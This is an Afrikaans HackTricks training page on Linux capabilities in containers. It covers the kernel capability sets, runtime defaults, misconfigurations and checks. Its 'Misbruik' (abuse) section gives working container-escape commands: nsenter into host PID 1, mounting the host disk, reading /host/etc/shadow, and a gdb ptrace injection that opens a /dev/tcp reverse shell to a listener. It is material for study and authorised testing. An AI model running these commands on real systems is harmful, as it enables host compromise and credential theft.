# <span class="translation-source-anchor" id="linux-capabilities-in-containers"></span>Linux-vermoëns in houers

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Oorsig

Linux-vermoëns is een van die belangrikste dele van houersekuriteit, omdat hulle ’n subtiele maar fundamentele vraag beantwoord: **wat beteken “root” werklik binne ’n houer?** Op ’n gewone Linux-stelsel het UID 0 histories ’n baie breë stel voorregte geïmpliseer. In moderne kerns word daardie voorreg in kleiner eenhede opgedeel wat vermoëns genoem word. ’n Proses kan as root loop en steeds nie oor baie kragtige bewerkings beskik nie as die betrokke vermoëns verwyder is. <sup>[[1]](#references)</sup>

Houers maak sterk op hierdie onderskeid staat. Baie werkladings word steeds om redes van versoenbaarheid of eenvoud as UID 0 binne die houer geloods. Sonder om vermoëns te laat vaar, sou dit veels te gevaarlik wees. Wanneer vermoëns laat vaar word, kan ’n gerootte proses in ’n houer steeds baie gewone take binne die houer uitvoer, terwyl toegang tot meer sensitiewe kernbewerkings geweier word. Daarom beteken ’n houerdop wat `uid=0(root)` wys nie outomaties “root op die gasheer” of selfs “breë kernvoorregte” nie. Die vermoënstelle bepaal hoeveel daardie root-identiteit werklik werd is.

Sien die volgende vir die volledige verwysing na Linux-vermoëns en talle voorbeelde van misbruik:

{{#ref}}
../../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="operation"></span>Bewerking

Vermoëns word in verskeie stelle nagespoor, insluitend die toegelate, effektiewe, oorerfbare, omgewings- en begrensingsstelle. Vir baie houerbeoordelings is die presiese kernsemantiek van elke stel minder onmiddellik belangrik as die uiteindelike praktiese vraag: **watter bevoorregte bewerkings kan hierdie proses op die oomblik suksesvol uitvoer, en watter toekomstige voorregteverhogings is steeds moontlik?** <sup>[[1]](#references)</sup>

Die rede waarom dit saak maak, is dat baie tegnieke om uit ’n houer te breek eintlik vermoënprobleme is wat as houerprobleme vermom is. ’n Werklading met `CAP_SYS_ADMIN` kan toegang kry tot ’n groot hoeveelheid kernfunksionaliteit waaraan ’n gewone root-proses in ’n houer nie behoort te raak nie. ’n Werklading met `CAP_NET_ADMIN` word baie gevaarliker as dit ook die gasheernetwerknaamruimte deel. ’n Werklading met `CAP_SYS_PTRACE` word baie interessanter as dit gasheerprosesse deur PID-deling met die gasheer kan sien. In Docker of Podman kan dit verskyn as `--pid=host`; in Kubernetes verskyn dit gewoonlik as `hostPID: true`.

Met ander woorde, die vermoënstel kan nie in isolasie beoordeel word nie. Dit moet saam met naamruimtes, seccomp en MAC-beleid gelees word.

## <span class="translation-source-anchor" id="lab"></span>Laboratorium

’n Baie direkte manier om vermoëns binne ’n houer te ondersoek, is:

```bash
docker run --rm -it debian:stable-slim bash
apt-get update && apt-get install -y libcap2-bin
capsh --print
```

Jy kan ook ’n meer beperkende houer vergelyk met een waaraan alle vermoëns toegeken is:

```bash
docker run --rm debian:stable-slim sh -c 'grep CapEff /proc/self/status'
docker run --rm --cap-add=ALL debian:stable-slim sh -c 'grep CapEff /proc/self/status'
```

Om die uitwerking van ’n beperkte toevoeging te sien, probeer om alles te laat weg en net een vermoë terug te voeg:

```bash
docker run --rm --cap-drop=ALL --cap-add=NET_BIND_SERVICE debian:stable-slim sh -c 'grep CapEff /proc/self/status'
```

Hierdie klein eksperimente help wys dat ’n looptyd nie bloot ’n Boolese waarde genaamd "bevoorreg" aan- of afskakel nie. Dit vorm die werklike voorregoppervlak wat vir die proses beskikbaar is.

## <span class="translation-source-anchor" id="high-risk-capabilities"></span>Vermoëns met ’n hoë risiko

Vermoëns word ontsnappingsprimitiewe slegs wanneer hul bewerking ’n **hulpbron onder beheer van die gasheer** bereik. Die kombinasies met ’n hoë risiko wat telkens voorkom, is:

- **`CAP_SYS_ADMIN`** saam met ’n gasheer-PID, bloktoestel of skryfbare kernbeheerpad. Om by ’n teiken se monteernaamruimte aan te sluit, vereis boonop `CAP_SYS_CHROOT`; om ’n blokgebaseerde lêerstelsel te monteer, vereis `CAP_SYS_ADMIN` in die aanvanklike gebruikersnaamruimte.
- **`CAP_SYS_PTRACE`** saam met sigbaarheid van gasheer-PID’s en ’n gasheerproses waaraan geheg kan word. `CAP_SYS_ADMIN` word nie vir ptrace-inspuiting vereis nie.
- **`CAP_DAC_OVERRIDE` of `CAP_DAC_READ_SEARCH`** saam met ’n bereikbare gasheerlêerstelsel. Hierdie vermoëns omseil verskillende DAC-kontroles, maar skep nie ’n gasheerlêerstelsel-aansig nie.
- **`CAP_SYS_MODULE`** in die aanvanklike gebruikersnaamruimte saam met ’n aanvaarde, kernversoenbare module. Gewone Linux-houers deel die nodus se kern; VM- of gebruikersruimtekern-looptye verander daardie grens.
- **`CAP_MKNOD`** in die aanvanklike gebruikersnaamruimte saam met ’n werklike gasheertoestel wat reeds deur die toestelsigroep toegelaat word. Om ’n nodus te skep, omseil nie die toestelsigroep nie.
- **`CAP_SYS_RAWIO`** saam met ’n blootgestelde en bruikbare geheue-, I/O-poort-, PCI- of toestelbeheer-koppelvlak.
- **`CAP_SYS_BOOT`** saam met die aanvanklike PID-naamruimte om die gasheer te herlaai, of ’n bruikbare en toegelate kexec-pad vir kernvervanging.
- **`CAP_NET_ADMIN`** in die gasheernetwerknaamruimte vir direkte beheer oor die nodus se netwerktoestand. **`CAP_NET_RAW`** kan deel wees van ’n protokolspesifieke ontsnapping, maar rou sokke alleen is nie ’n nodusdop nie.

`CAP_SYS_CHROOT` word doelbewus nie as ’n alleenstaande ontsnappingsvermoë gelys nie. Dit kan vereis word vir `setns()` van ’n monteernaamruimte en kan ’n reeds toeganklike gasheerboom makliker maak om te gebruik, maar `chroot()` alleen stel nie daardie boom bloot of verleen nuwe lêerstelseltoestemmings nie. Net so bied `CAP_BPF` en `CAP_PERFMON` toegang tot kragtige telemetrie en die kernaanvalsoppervlak, maar sonder ’n afsonderlike kernkwesbaarheid is hul gewone bewerkings nie generiese houerontsnappings nie.

## <span class="translation-source-anchor" id="runtime-usage"></span>Gebruik in looptye

Docker, Podman, stapels gebaseer op containerd en CRI-O gebruik almal vermoëbeheer, maar hul verstekwaardes en bestuurskoppelvlakke verskil. Docker stel dit direk beskikbaar deur vlae soos `--cap-drop` en `--cap-add`. Podman bied soortgelyke kontroles en kombineer dit dikwels met wortellose uitvoering as ’n bykomende veiligheidslaag. Kubernetes stel die byvoeging en weglating van vermoëns deur die Pod- of houer-`securityContext` beskikbaar; laervlak-looptye druk die gevolglike stelle in die OCI-looptydkonfigurasie uit. Stelselhoueromgewings soos LXC en Incus steun ook op vermoëbeheer, maar hul breër integrasie met die gasheer kan operateurs in die versoeking bring om verstekwaardes meer aggressief te verslap as wat hulle vir ’n toepassinghouer sou doen. <sup>[[2]](#references)</sup> <sup>[[3]](#references)</sup> <sup>[[4]](#references)</sup> <sup>[[5]](#references)</sup> <sup>[[6]](#references)</sup>

Dieselfde beginsel geld vir almal: ’n vermoë wat tegnies toegeken kan word, is nie noodwendig een wat toegeken behoort te word nie. Baie werklike voorvalle begin wanneer ’n operateur ’n vermoë byvoeg bloot omdat ’n werklas onder ’n strenger konfigurasie misluk het en die span ’n kitsoplossing nodig gehad het.

## <span class="translation-source-anchor" id="misconfigurations"></span>Verkeerde konfigurasies

Die mees voor die hand liggende fout is **`--cap-add=ALL`** in Docker-/Podman-agtige CLI’s, maar dit is nie die enigste nie. In die praktyk is ’n meer algemene probleem om een of twee uiters kragtige vermoëns toe te ken, veral `CAP_SYS_ADMIN`, om “die toepassing te laat werk” sonder om ook die gevolge vir naamruimtes, seccomp en aankoppelings te verstaan. Nog ’n algemene fout is om ekstra vermoëns met die deel van gasheernaamruimtes te kombineer. In Docker of Podman kan dit voorkom as `--pid=host`, `--network=host` of `--userns=host`; in Kubernetes verskyn die ooreenstemmende blootstelling gewoonlik deur werkladinginstellings soos `hostPID: true` of `hostNetwork: true`. Elkeen van hierdie kombinasies verander wat die vermoë in werklikheid kan beïnvloed.

Dit gebeur ook dikwels dat administrateurs glo dat ’n werklading steeds betekenisvol beperk is omdat dit nie ten volle `--privileged` is nie. Soms is dit waar, maar soms is die effektiewe sekuriteitsposisie reeds na genoeg aan bevoorreg dat die onderskeid operasioneel nie meer saak maak nie.

## <span class="translation-source-anchor" id="abuse"></span>Misbruik

Begin deur die effektiewe stelle, gebruikernaamruimte-kartering, seccomp-toestand, naamruimtes, aankoppelings en toestelle aan te teken. ’n Vermoënaam sonder hierdie konteks bewys nie dat ’n ontsnapping moontlik is nie:

```bash
capsh --print
grep -E 'Cap(Inh|Prm|Eff|Bnd|Amb)|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map /proc/self/gid_map
ls -l /proc/self/ns
findmnt
```

### <span class="translation-source-anchor" id="cap_sys_admin-namespaces-and-block-devices"></span>`CAP_SYS_ADMIN`: naamruimtes en bloktoestelle

Met sigbaarheid van die gasheer se PID’s kan `CAP_SYS_ADMIN` naamruimtes op die gasheer binnegaan. Die aankoppelnaamruimte-bewerking vereis ook `CAP_SYS_CHROOT` in die oproeper se gebruikernaamruimte.

**Kontroleer die vermoë en inperking:**

```bash
capsh --print | grep -E 'cap_sys_admin|cap_sys_chroot'
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map /proc/self/gid_map
```

**Ondersoek die teiken:** bevestig dat die gasheer se PID’s gedeel word aan die hand van die houer-/Pod-konfigurasie of ’n onmiskenbare proseslys van die gasheer, en ondersoek dan die teiken se naamruimtes. ’n Plaaslike PID 1 bestaan ook in private PID-naamruimtes, dus bewys die teenwoordigheid daarvan alleen nie dat die gasheer se PID’s gedeel word nie.

```bash
ps -eo pid,user,comm,args
target_pid=1
tr '\0' ' ' <"/proc/${target_pid}/cmdline"; echo
ls -l "/proc/${target_pid}/ns/"{mnt,pid,net,ipc,uts,user}
```

**Benut die naamruimtepad:**

```bash
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/sh
id
findmnt /
```

Die vermoëkontroles moet slaag in die gebruikernaamruimtes wat die teikens besit. `--pid=host` of Kubernetes se `hostPID: true` bied sigbaarheid; dit verleen nie die vermoëns nie.

Vir die alternatiewe bloktoestelpad, **ondersoek** die kandidate en **benut** dan die toeganklike lêerstelsel deur eers die gevalideerde kandidaat as leesalleen aan te koppel:

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/vda1  # Replace with the validated candidate.
mkdir -p /mnt/hostdisk
mount -o ro "${node_root_device}" /mnt/hostdisk
cat /mnt/hostdisk/etc/hostname
umount /mnt/hostdisk
```

Die toestelknooppunt moet bestaan, die toestelsgroep moet dit toelaat, en aankoppeling van bloklêerstelsels vereis `CAP_SYS_ADMIN` in die aanvanklike gebruikernaamruimte. ’n Gasheerwortellêerstelsel wat reeds by `/host` bind-aangekoppel is, gee toegang tot die gasheer **sonder** `CAP_SYS_ADMIN`; `chroot /host` is bloot gerieflik en vereis afsonderlik `CAP_SYS_CHROOT`.

### <span class="translation-source-anchor" id="reachable-host-root-direct-filesystem-execution"></span>Toeganklike gasheerwortel: direkte lêerstelseluitvoering

As die gasheerwortellêerstelsel reeds by `/host` aangekoppel is, bevestig eers die aankoppeling en gebruik dan die bestaande toegang direk. Hierdie pad is nie afhanklik van `CAP_SYS_ADMIN` nie:

```bash
findmnt -T /host -o TARGET,SOURCE,FSTYPE,OPTIONS
ls -la /host
chroot /host /bin/bash
```

As `chroot()` nie beskikbaar is nie, maar die gasheerbinêre lêer versoenbaar is met die houer se argitektuur en laaier, kan dit dikwels eerder deur die aangekoppelde boomstruktuur geroep word:

```bash
/host/bin/bash -p
export PATH=/host/usr/sbin:/host/usr/bin:/host/sbin:/host/bin:$PATH
```

Direkte lees- en skryfbewerkings onder `/host` is reeds ’n kompromittering van die gasheerlêerstelsel. `chroot()` of die uitvoering van ’n gasheerbinêre lêer maak daardie toegang bloot geriefliker; nie een van die bewerkings skep die gasheeraankoppeling of omseil ’n leesalleen-aankoppeling of MAC-beleid nie.

### <span class="translation-source-anchor" id="cap_sys_ptrace-host-process-injection"></span>`CAP_SYS_PTRACE`: inspuiting in gasheerprosesse

Met sigbaarheid van die gasheer se PID’s en `CAP_SYS_PTRACE` in die teiken se gebruikernaamruimte kan GDB ’n goedgekeurde gasheerproses `system()` laat aanroep. `CAP_SYS_ADMIN` word nie vereis nie.

**Kontroleer die vermoë en aanhegtingsbeheermaatreëls:**

```bash
capsh --print | grep cap_sys_ptrace
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
cat /proc/sys/kernel/yama/ptrace_scope 2>/dev/null
```

**Ondersoek en kies ’n weggooibare teiken:** bevestig dat die gasheer se PID’s gedeel word aan die hand van die konfigurasie of ’n onmiskenbare proseslys van die nodus; kies nooit PID 1 of ’n kritieke daemoon nie.

```bash
ps -eo pid,user,comm,args
target_pid=<approved-lab-process-pid>
readlink "/proc/${target_pid}/exe"
grep -E '^(Name|Uid|Gid|TracerPid|NoNewPrivs|Seccomp):' \
  "/proc/${target_pid}/status"
```

**Benut die gekose proses:**

```bash
# On a reachable assessment system:
nc -lvnp 4444

# In the container:
callback_ip=192.0.2.10
callback_port=4444
gdb -q -nx -batch -p "${target_pid}" \
  -ex "call (int) system(\"bash -c 'bash -i >& /dev/tcp/${callback_ip}/${callback_port} 0>&1'\")" \
  -ex detach
```

Die teiken moet aangeheg kan word en ’n bruikbare `system()`-simbool en Bash-loaipad hê. Yama, ’n toestand waarin geheuestortings nie toegelaat word nie, seccomp, gebruikersnaamruimtes en MAC-beleid kan die ketting blokkeer. GDB stop die teiken terwyl dit aangeheg is; gebruik dus slegs ’n weggooibare laboratoriumproses.

### <span class="translation-source-anchor" id="cap_dac_override-and-cap_dac_read_search-protected-host-files"></span>`CAP_DAC_OVERRIDE` en `CAP_DAC_READ_SEARCH`: beskermde gasheerlêers

Hierdie vermoëns gee nie toegang tot die gasheerlêerstelsel nie. As `/host` reeds ’n gasheeraankoppelpunt is, kan `CAP_DAC_READ_SEARCH` DAC-kontroles vir lees en soek omseil, en `CAP_DAC_OVERRIDE` kan ook gewone skryfkontroles omseil:

**Gaan die vermoëns na:**

```bash
capsh --print | grep -E 'cap_dac_override|cap_dac_read_search'
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
```

**Inventariseer die blootgestelde gasheerlêerstelsel en teikentoestemmings:**

```bash
findmnt -T /host -o TARGET,SOURCE,FSTYPE,OPTIONS
stat -c 'owner=%u:%g mode=%A path=%n' \
  /host/etc/shadow /host/root /host/var/lib/kubelet 2>/dev/null
find /host/var/lib/kubelet -maxdepth 3 -type f -readable -ls 2>/dev/null | head
```

**Toets die omseiling van lees- en skryfkontroles** in ’n weggooibare laboratorium:

```bash
head -n 1 /host/etc/shadow
printf 'DAC proof from uid=%s\n' "$(id -u)" >/host/root/ht-dac-proof
rm /host/root/ht-dac-proof
```

’n Slegs-lees-aankoppeling en LSM-reëls geld steeds. `CAP_DAC_READ_SEARCH` magtig ook `open_by_handle_at()`, maar ’n uitbreek soos Shocker vereis boonop ’n lêerbeskrywer vir ’n aankoppelpunt op dieselfde onderliggende lêerstelsel, geldige of vindbare handvatsels, ’n versoenbare lêerstelsel-/bergingsuitleg, en dat geen looptyd- of LSM-blokkering dit verhinder nie. Dit bied nie arbitrêre toegang tot elke lêerstelsel buite die aankoppelnaamruimte nie.

### <span class="translation-source-anchor" id="cap_sys_module-shared-kernel-execution"></span>`CAP_SYS_MODULE`: uitvoering in die gedeelde kern

In ’n gewone Linux-houer loop ’n aanvaarde module in die gedeelde gasheerkern.

**Kontroleer die vermoë en die omvang van die gebruikersnaamruimte:**

```bash
capsh --print | grep cap_sys_module
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**Inventariseer die voorvereistes vir die laai van modules:**

```bash
uname -r
cat /proc/sys/kernel/modules_disabled
cat /sys/kernel/security/lockdown 2>/dev/null
grep -E 'CONFIG_MODULES=|CONFIG_MODULE_SIG(_FORCE)?=' \
  "/boot/config-$(uname -r)" 2>/dev/null
modinfo /lab/ht-proof.ko
```

**Voer slegs ’n uitbuiting uit met ’n versoenbare, vooraf nagegane bewysmodule op ’n weggooibare nodus:**

```bash
insmod /lab/ht-proof.ko
grep '^ht_proof ' /proc/modules
rmmod ht_proof
```

Die vermoë moet effektief wees in die aanvanklike gebruikersnaamruimte. Die kernweergawe en -konfigurasie, modulesignature, toesluitmodus, seccomp en LSM-beleid moet die laai toelaat. Kata, gVisor, Hyper-V-isolasie en soortgelyke looptydomgewings verander watter kerngrens die werklas bereik.

### <span class="translation-source-anchor" id="cap_mknod-create-a-permitted-device-handle"></span>`CAP_MKNOD`: skep ’n toegelate toestelhandvatsel

`CAP_MKNOD` skep ’n toestelnodus, maar omseil nie die toestel-cgroup nie. Toestelskepping is nie naamruimtegebonde nie; daarom moet die vermoë effektief wees in die aanvanklike gebruikersnaamruimte.

**Kontroleer die vermoë en die omvang van die gebruikersnaamruimte:**

```bash
capsh --print | grep cap_mknod
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**Inventariseer die werklike toestelle, hul majeur-/mineurnommers en enige sigbare cgroup-v1-toelatingslys:**

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS 2>/dev/null
for device_file in /sys/class/block/*/dev; do
  printf '%s %s\n' "${device_file}" "$(cat "${device_file}")"
done
cat /sys/fs/cgroup/devices/devices.list 2>/dev/null
```

**Toets ’n gevalideerde kandidaat uit die ext-familie in leesalleenmodus:**

```bash
node_block_name=vda1                       # Replace with the validated candidate.
device_numbers=$(cat "/sys/class/block/${node_block_name}/dev")
device_major=${device_numbers%:*}
device_minor=${device_numbers#*:}
mknod /dev/ht-node-root b "${device_major}" "${device_minor}"
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

Ander lêerstelsels vereis ’n ooreenstemmende leesalleenhulpmiddel; om die toestel aan te koppel vereis boonop `CAP_SYS_ADMIN`. `Operation not permitted` wanneer die geskepte nodus oopgemaak word, dui gewoonlik daarop dat die toestel-cgroup dit steeds blokkeer. Onder cgroup v2 word toestellêertoegang gewoonlik met BPF afgedwing, en bestaan daar geen `devices.list`-lêer nie; daarom is ’n suksesvolle oopmaak die beslissende toets.

### <span class="translation-source-anchor" id="cap_sys_rawio-exposed-raw-io-interface"></span>`CAP_SYS_RAWIO`: blootgestelde rou-invoer-/uitvoer-koppelvlak

Daar is geen draagbare, generiese loonvrag nie: geldige adresse en uitwerkings hang af van die hardeware en kernkonfigurasie.

**Kontroleer die vermoë en die omvang van die gebruikersnaamruimte:**

```bash
capsh --print | grep cap_sys_rawio
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**Inventariseer blootgestelde rou koppelvlakke, hardeware en drywers:**

```bash
ls -l /dev/mem /dev/port 2>/dev/null
lspci -nnk 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

**Benut dit slegs met ’n goedgekeurde bewys vir die geïdentifiseerde toestel en adresreeks.** As `/dev/mem` die laboratoriumgoedgekeurde koppelvlak is, bewys hierdie sjabloon dat nodugeheue blootgelê word sonder om die inhoud daarvan af te druk:

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

Die adres moet uit die laboratorium se hardewarekaart kom, omdat die lees van sommige MMIO-streke newe-effekte kan hê. ’n Generiese geheue-skryfopdrag sal misleidend en onveilig wees: dieselfde adres kan op een masjien onskadelik wees en op ’n ander masjien hardeware of kerngeheue beheer. Toestel-cgroups, lêerstelseltoestemmings, streng `/dev/mem`-beleid, kernsluiting, virtualisering en LSM-beleid verhinder dikwels nuttige toegang.

### <span class="translation-source-anchor" id="cap_sys_boot-namespace-reboot-or-kernel-replacement"></span>`CAP_SYS_BOOT`: herlaai van naamruimte of vervanging van kern

In ’n private PID-naamruimte beëindig `reboot()` die init-proses van daardie naamruimte, eerder as om die gasheer te herlaai. Die herlaai van die gasheer vereis dus die aanvanklike PID-naamruimte, gewoonlik deur PID-deling met die gasheer. ’n kexec-pad vereis ook ’n versoenbare kernbeeld en permissiewe sluitings-/handtekeningbeleid:

**Kontroleer die vermoë:**

```bash
capsh --print | grep cap_sys_boot
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**Inventariseer die PID-naamruimte- en kexec-voorvereistes:** bevestig PID-deling met die gasheer aan die hand van die werklasopstelling, omdat ’n skakel na ’n PID-naamruimte op sigself nie aandui of dit die nodus se aanvanklike naamruimte is nie.

```bash
ps -p 1 -o pid,user,comm,args
readlink /proc/self/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

**Benut dit slegs wanneer die herlaai van ’n weggooibare laboratoriumnodus uitdruklik deel van die oefening is:**

```bash
sync
reboot -f
```

Moenie daardie opdrag uitvoer of ’n kern laai op ’n nodus wat gedeel word bloot om die vermoë te bewys nie. In ’n private PID-naamruimte beëindig dit slegs die init-proses van daardie naamruimte en demonstreer dit nie ’n impak op die gasheer nie.

### <span class="translation-source-anchor" id="cap_net_admin-and-cap_net_raw-host-network-paths"></span>`CAP_NET_ADMIN` en `CAP_NET_RAW`: netwerkpaaie na die gasheer

`CAP_NET_ADMIN` is slegs van toepassing op die huidige netwerknaamruimte.

**Kontroleer die vermoëns en die inperking:**

```bash
capsh --print | grep -E 'cap_net_admin|cap_net_raw'
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
```

**Inventariseer die huidige netwerk en bevestig netwerkdeling met die gasheer aan die hand van die werklasopstelling:**

```bash
readlink /proc/self/ns/net
ip -brief address
ip route
nft list ruleset 2>/dev/null || iptables-save 2>/dev/null
```

**Toets `CAP_NET_ADMIN` op ’n omkeerbare manier:** met netwerkdeling met die gasheer is die tydelike koppelvlak ’n noduskoppelvlak.

```bash
ip link add ht-net-admin-proof type dummy
ip addr add 192.0.2.1/32 dev ht-net-admin-proof
ip link set ht-net-admin-proof up
ip -brief addr show ht-net-admin-proof
ip link delete ht-net-admin-proof
```

`CAP_NET_RAW` laat RAW- en PACKET-sokke toe, maar is nie ’n algemene dop na die gasheer nie. Om die gedokumenteerde GCE-ketting te **inventariseer** , kontroleer die metadata-roete en neem waar of onversleutelde verkeer van die gasgasheeragent sigbaar is:

```bash
ip route get 169.254.169.254
tcpdump -ni any -c 20 'host 169.254.169.254'
```

As die ooreenstemmende voorvereistes bestaan, **benut** die omgewingspesifieke ketting soos gedokumenteer in [GCP - Network Docker Escape](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html): vang die versoek en volgordenommer vas, spuit die vervalste metadata-antwoord met ’n SSH-sleutel in en bevestig dan toegang tot die gasheer. Die ketting het worteltoegang, netwerkdeling met die gasheer, `CAP_NET_ADMIN`, `CAP_NET_RAW`, onversleutelde GCE-metadataverkeer en ’n versoek van die gasgasheeragent waarvoor ’n wedlooptoestand geskep kan word, vereis; moderne vervoer- of agentgedrag kan dit onwerkbaar maak.

### <span class="translation-source-anchor" id="local-origin-restrictions-and-interface-addresses"></span>Beperkings op plaaslike oorsprong en koppelvlakadresse

’n Luisteraar kan verbindings verwerp waarvan die bron `127.0.0.1` is, maar ’n ander adres wat aan dieselfde netwerknaamruimte toegeken is, miskyk. Waar die luisteraar vanaf daardie koppelvlak bereikbaar is, vergelyk ’n teruglusverbinding met een wat aan ’n bestaande plaaslike adres wat nie ’n teruglusadres is nie, gebind is. `CAP_NET_ADMIN` kan koppelvlakkonfigurasie in die huidige naamruimte toelaat, maar dit is nie nodig as ’n gepaste adres reeds toegeken is nie. `CAP_NET_RAW` is nie ’n voorvereiste vir ’n gewone TCP-verbinding nie. Dit is ’n klassifikasiefout vir die bronadres, nie ’n ontsnapping uit die houer of ’n bewys dat die toepassing ’n bevoorregte versoek sal magtig nie.<sup>[[1]](#references)[[7]](#references)</sup>

Vir ’n WebSocket-luisteraar bevestig ’n geldige HTTP-antwoord `101 Switching Protocols` dat die openingskuddruk voltooi is; ’n daaropvolgende fout op toepassingsvlak kan wys dat die verbinding die hanteerder bereik het. Nie een van die antwoorde bewys dat verifikasie of die aangevraagde bewerking geslaag het nie.<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Kontroles

Die doel van die vermoëkontroles is nie net om rou waardes uit te stort nie, maar om te verstaan of die proses genoeg voorregte het om sy huidige naamruimtesituasie en koppelpuntopstelling gevaarlik te maak.

```bash
capsh --print                    # Human-readable capability sets and securebits
grep '^Cap' /proc/self/status    # Raw kernel capability bitmasks
```

Wat hier interessant is:

- `capsh --print` is die maklikste manier om vermoëns met ’n hoë risiko raak te sien, soos `cap_sys_admin`, `cap_sys_ptrace`, `cap_net_admin` of `cap_sys_module`.
- Die `CapEff`-reël in `/proc/self/status` wys wat tans werklik effektief is, nie net wat moontlik in ander stelle beskikbaar is nie.
- ’n Vermoënsdump word baie belangriker as die houer ook gasheer-PID-, netwerk- of gebruikersnaamruimtes deel, of skryfbare gasheerkoppelings het.

Nadat die rou vermoë-inligting ingesamel is, is die volgende stap om dit te interpreteer. Vra of die proses wortel is, of gebruikersnaamruimtes aktief is, of gasheerruimtes gedeel word, of seccomp afgedwing word, en of AppArmor of SELinux steeds die proses beperk. ’n Vermoëstel op sy eie is slegs deel van die storie, maar dit verklaar dikwels waarom een houerontsnapping werk en ’n ander misluk, al lyk die beginpunt dieselfde.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Looptydstandaarde

| Looptyd / platform | Verstektoestand | Verstekgedrag | Algemene handmatige verswakking |
| --- | --- | --- | --- |
| Docker Engine | Verstek ’n verminderde vermoëstel | Docker handhaaf ’n verstektoelatingslys van vermoëns en laat die res weg | `--cap-add=<cap>`, `--cap-drop=<cap>`, `--cap-add=ALL`, `--privileged` |
| Podman | Verstek ’n verminderde vermoëstel | Podman-houers is verstek onbevoorreg en gebruik ’n verminderde vermoëmodel | `--cap-add=<cap>`, `--cap-drop=<cap>`, `--privileged` |
| Kubernetes | Erf looptydstandaarde tensy dit verander word | As geen `securityContext.capabilities` gespesifiseer word nie, kry die houer die verstekvermoëstel van die looptydomgewing | `securityContext.capabilities.add`, sonder om `drop: [\"ALL\"]` te gebruik, `privileged: true` |
| containerd / CRI-O onder Kubernetes | Gewoonlik die verstek van die looptydomgewing | Die effektiewe stel hang af van die looptydomgewing en die Pod-spesifikasie | dieselfde as die Kubernetes-ry; direkte OCI/CRI-konfigurasie kan ook vermoëns uitdruklik byvoeg |

Vir Kubernetes is die belangrike punt dat die API nie een universele verstekvermoëstel definieer nie. As die Pod nie vermoëns byvoeg of laat val nie, erf die werklas die verstek van die looptydomgewing vir daardie nodus.

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [capabilities(7) - Linux-handleidingbladsy](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [2] [Open Container Initiative - Linux-houerkonfigurasie](https://github.com/opencontainers/runtime-spec/blob/main/config-linux.md#process)
- [3] [Docker Docs - Runtime privilege and Linux capabilities](https://docs.docker.com/engine/containers/run/#runtime-privilege-and-linux-capabilities)
- [4] [Kubernetes-dokumentasie - Stel vermoëns vir ’n houer in](https://kubernetes.io/docs/tasks/configure-pod-container/security-context/#set-capabilities-for-a-container)
- [5] [Podman-dokumentasie - `--cap-add` en `--cap-drop`](https://docs.podman.io/en/latest/markdown/podman-run.1.html#cap-add-capability)
- [6] [Incus-dokumentasie - Sekuriteit](https://linuxcontainers.org/incus/docs/main/explanation/security/)
- [7] [ip(7) - Linux IPv4-protokolimplementering](https://man7.org/linux/man-pages/man7/ip.7.html)
- [8] [RFC 6455 - Die WebSocket-protokol](https://www.rfc-editor.org/rfc/rfc6455.html)
